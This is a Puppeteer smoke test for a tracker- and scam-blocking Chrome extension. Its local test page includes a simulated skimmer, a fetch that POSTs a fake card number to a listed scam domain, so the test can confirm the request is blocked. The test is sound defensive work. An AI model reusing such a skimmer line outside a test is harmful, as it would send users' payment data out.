// Copyright (C) 2026 Aakash Patel. Part of Tracewall.
// SPDX-License-Identifier: GPL-3.0-or-later

// Smoke test: loads Tracewall into a real Chrome with a fresh profile and checks
// that the main features work end to end. Unit tests (npm test) cannot catch a
// background script that fails to start: the filter rules keep blocking, but
// nothing else works. This can.
//
// Offline and repeatable: the test page is served from 127.0.0.1 and only asks
// for tracker and scam addresses that Tracewall blocks before they reach the
// network.
//
//   npm run smoke                      (Chrome from CHROME_PATH or Puppeteer's cache)
//   CHROME_PATH=/path/to/chrome npm run smoke
//   TRACEWALL_DIR=../other-copy npm run smoke

import puppeteer from 'puppeteer-core';
import { createServer } from 'node:http';
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

// TRACEWALL_DIR: test another copy of the extension (an older build, say) with this test.
const EXT = process.env.TRACEWALL_DIR ? path.resolve(process.env.TRACEWALL_DIR) + '/' : fileURLToPath(new URL('../../', import.meta.url));
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function findChrome() {
  if (process.env.CHROME_PATH) return process.env.CHROME_PATH;
  const cache = path.join(os.homedir(), '.cache/puppeteer/chrome');
  const builds = existsSync(cache) ? readdirSync(cache).sort().reverse() : [];
  for (const b of builds) {
    for (const exe of [
      'chrome-mac-arm64/Google Chrome for Testing.app/Contents/MacOS/Google Chrome for Testing',
      'chrome-mac-x64/Google Chrome for Testing.app/Contents/MacOS/Google Chrome for Testing',
      'chrome-linux64/chrome',
    ]) if (existsSync(path.join(cache, b, exe))) return path.join(cache, b, exe);
  }
  throw new Error('No Chrome found: set CHROME_PATH, or run npx @puppeteer/browsers install chrome@stable');
}

// A scam site from the shipped list: its page must show the warning, and a page
// sending data to it (a skimmer) must be blocked.
const scams = JSON.parse(readFileSync(new URL('rules/scams.json', `file://${EXT}`), 'utf8'));
const SCAM = scams.find((r) => r.action.type === 'redirect').condition.requestDomains.find((d) => /^[a-z0-9-]+\.[a-z]{2,}$/.test(d));

const PAGE = `<!doctype html><title>Tracewall smoke test</title><h1>News</h1>
<script src="https://www.google-analytics.com/analytics.js"></script>
<script src="https://www.googletagmanager.com/gtag/js?id=G-TEST"></script>
<script src="https://connect.facebook.net/en_US/fbevents.js"></script>
<script src="https://securepubads.g.doubleclick.net/tag/js/gpt.js"></script>
<script>
  window.skim = fetch('https://${SCAM}/collect', { method: 'POST', body: 'card=4242' }).then(() => 'sent', () => 'blocked');
</script>`;

const results = [];
async function check(name, fn) {
  try {
    const detail = await fn();
    results.push({ name, ok: true });
    console.log(`ok   ${name}${detail ? ` (${detail})` : ''}`);
  } catch (e) {
    results.push({ name, ok: false });
    console.log(`FAIL ${name}: ${e.message}`);
  }
}
const assert = (cond, msg) => { if (!cond) throw new Error(msg); };

const server = createServer((req, res) => { res.writeHead(200, { 'content-type': 'text/html' }); res.end(PAGE); });
await new Promise((r) => server.listen(0, '127.0.0.1', r));
const pageUrl = `http://127.0.0.1:${server.address().port}/news.html`;

const profile = mkdtempSync(path.join(os.tmpdir(), 'tracewall-smoke-'));
const browser = await puppeteer.launch({
  executablePath: findChrome(), headless: false, enableExtensions: true, userDataDir: profile,
  defaultViewport: { width: 1280, height: 800 },
  ignoreDefaultArgs: ['--enable-automation', '--disable-extensions'],
  args: [`--load-extension=${EXT}`, `--disable-extensions-except=${EXT}`, '--no-first-run', '--no-default-browser-check', '--lang=en-US', ...(process.env.CI ? ['--no-sandbox'] : [])],
  protocolTimeout: 60000,
});
const pageErrors = [];
const watch = (p, label) => p.on('pageerror', (e) => pageErrors.push(`${label}: ${e.message}`));

try {
  const swTarget = await browser.waitForTarget((t) => t.type() === 'service_worker' && t.url().endsWith('/src/background.js'), { timeout: 20000 });
  const id = new URL(swTarget.url()).host;
  const sw = await swTarget.worker();
  const ext = (p) => `chrome-extension://${id}/${p}`;
  await sleep(3000);

  await check('background script started (its listeners are registered)', async () => {
    const l = await sw.evaluate(() => ({
      blocks: chrome.webRequest.onErrorOccurred.hasListeners(),
      messages: chrome.runtime.onMessage.hasListeners(),
      install: chrome.runtime.onInstalled.hasListeners(),
      alarms: chrome.alarms.onAlarm.hasListeners(),
    }));
    assert(Object.values(l).every(Boolean), `missing listeners: ${JSON.stringify(l)}`);
  });

  await check('welcome page opens on install', async () => {
    const t = await browser.waitForTarget((t) => t.url().startsWith(ext('src/welcome/')), { timeout: 10000 });
    assert(t, 'no welcome tab');
  });

  await check('filter rulesets are on', async () => {
    const on = await sw.evaluate(() => chrome.declarativeNetRequest.getEnabledRulesets());
    for (const r of ['ads', 'privacy', 'scams']) assert(on.includes(r), `${r} is off (${on})`);
    return on.join(', ');
  });

  const page = await browser.newPage();
  let blockedByClient = 0;
  page.on('requestfailed', (r) => { if (/BLOCKED_BY_CLIENT/.test(r.failure()?.errorText ?? '')) blockedByClient++; });
  await page.goto(pageUrl, { waitUntil: 'load' });
  await sleep(4000);
  const tabId = await sw.evaluate(async (u) => (await chrome.tabs.query({ url: u }))[0]?.id, pageUrl);

  await check('tracker requests are blocked', async () => {
    assert(blockedByClient >= 3, `only ${blockedByClient} blocked`);
    return `${blockedByClient} blocked`;
  });

  await check('a skimmer sending data to a known scam site is blocked', async () => {
    const r = await page.evaluate(() => window.skim);
    assert(r === 'blocked', `request was ${r}`);
  });

  await check('blocks are recorded for the tab and in history', async () => {
    const s = await sw.evaluate(async (t) => {
      const session = (await chrome.storage.session.get(`tab:${t}`))[`tab:${t}`];
      const local = await chrome.storage.local.get(null);
      return { tab: JSON.stringify(session ?? '').length, days: Object.keys(local).filter((k) => k.startsWith('history:')).length, stats: Boolean(local.stats) };
    }, tabId);
    assert(s.tab > 10 && s.days > 0 && s.stats, JSON.stringify(s));
  });

  await check('popup shows the blocked count for the page', async () => {
    const pp = await browser.newPage();
    watch(pp, 'popup');
    await pp.evaluateOnNewDocument((u) => {
      const q = chrome.tabs.query.bind(chrome.tabs);
      chrome.tabs.query = (info) => (info && info.active ? q({ url: u }) : q(info));
    }, pageUrl);
    await pp.goto(ext('src/popup/popup.html'), { waitUntil: 'load' });
    await sleep(1500);
    const n = Number((await pp.$eval('#count-number', (e) => e.textContent)).replace(/\D/g, ''));
    await pp.close();
    assert(n > 0, `count is ${n}`);
    return `${n}`;
  });

  await check('history page: "Who follows you" names the companies', async () => {
    const h = await browser.newPage();
    watch(h, 'history');
    await h.goto(ext('src/history/history.html'), { waitUntil: 'load' });
    await sleep(2000);
    const names = await h.$$eval('#follow-list li', (li) => li.map((e) => e.textContent));
    await h.close();
    assert(names.some((t) => /Google/.test(t)), `list: ${names.join(' | ') || 'empty'}`);
    return `${names.length} companies`;
  });

  await check('achievements are unlocked', async () => {
    let n = 0;
    for (let i = 0; i < 10 && !n; i++) {
      n = await sw.evaluate(async () => Object.keys((await chrome.storage.local.get('achievements')).achievements?.unlocked ?? {}).length);
      if (!n) await sleep(1000);
    }
    assert(n > 0, 'no badge unlocked after blocking');
    return `${n} badge levels`;
  });

  await check('opening a known scam site shows the warning page', async () => {
    const p = await browser.newPage();
    watch(p, 'warning');
    await p.goto(`https://${SCAM}/`, { waitUntil: 'load', timeout: 15000 }).catch(() => {});
    await sleep(1000);
    const url = p.url();
    await p.close();
    assert(url.startsWith(ext('src/warning/warning.html')), `landed on ${url}`);
  });

  await check('"Pause for 10 minutes" stops blocking, and the main switch brings it back', async () => {
    const control = await browser.newPage();
    await control.goto(ext('src/history/history.html'), { waitUntil: 'load' });
    const send = (msg) => control.evaluate((m) => chrome.runtime.sendMessage(m), msg);
    const blockedOnReload = async () => {
      const before = blockedByClient;
      await page.bringToFront();
      await page.reload({ waitUntil: 'load' }).catch(() => {});
      await sleep(2500);
      return blockedByClient - before;
    };
    await send({ type: 'pause' });
    await sleep(500);
    const state = await control.evaluate(() => chrome.storage.local.get(['enabled', 'pausedUntil']));
    assert(state.enabled === false && state.pausedUntil > Date.now(), `after pause: ${JSON.stringify(state)}`);
    const whilePaused = await blockedOnReload();
    assert(whilePaused === 0, `${whilePaused} requests still blocked while paused`);
    await send({ type: 'setEnabled', enabled: true });
    await sleep(500);
    const afterOn = await blockedOnReload();
    await control.close();
    assert(afterOn >= 3, `only ${afterOn} blocked after turning back on`);
    return `paused: 0 blocked, back on: ${afterOn} blocked`;
  });

  await check('every extension page opens without script errors', async () => {
    const pages = ['src/popup/popup.html', 'src/history/history.html', 'src/options/options.html', 'src/welcome/welcome.html', 'src/recap/recap.html', 'src/warning/warning.html'];
    for (const p of pages) {
      const tab = await browser.newPage();
      watch(tab, p);
      await tab.goto(ext(p), { waitUntil: 'load' });
      await sleep(1200);
      await tab.close();
    }
    assert(!pageErrors.length, pageErrors.join('\n'));
    return `${pages.length} pages`;
  });
} finally {
  await browser.close().catch(() => {});
  server.close();
  rmSync(profile, { recursive: true, force: true });
}

const failed = results.filter((r) => !r.ok).length;
console.log(`\n${results.length - failed} of ${results.length} checks passed`);
process.exit(failed ? 1 : 0);
